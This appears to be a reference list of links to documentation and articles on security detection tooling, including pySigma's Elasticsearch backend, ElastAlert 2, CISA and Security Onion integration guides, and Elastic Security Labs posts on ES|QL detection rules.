- [pySigma Elasticsearch backend](https://github.com/SigmaHQ/pySigma-backend-elasticsearch)
- [ElastAlert 2](https://github.com/jertel/elastalert2)
- [ElastAlert 2: Rule types and settings](https://github.com/jertel/elastalert2/blob/master/docs/source/ruletypes.rst)
- [ElastAlert 2: Alerters](https://github.com/jertel/elastalert2/blob/master/docs/source/alerts.rst)
- [ElastAlert 2: FAQ](https://github.com/jertel/elastalert2/blob/master/docs/source/recipes/faq.rst)
- [CISA Logging Made Easy: ElastAlert2 integration](https://github.com/cisagov/lme-docs/blob/main/docs/integrations/elastalert.md)
- [Security Onion: ElastAlert](https://github.com/Security-Onion-Solutions/securityonion-docs/blob/master/elastalert.rst)
- [Elastic Security Labs: AI-assisted ES|QL detection rule creation](https://www.elastic.co/security-labs/ai-esql-detection-rule-creation)
- [Elastic Security Labs: Triaging noisy curl and wget alerts with ES|QL COMPLETION](https://www.elastic.co/security-labs/esql-completion-curl-wget-detection-triage)
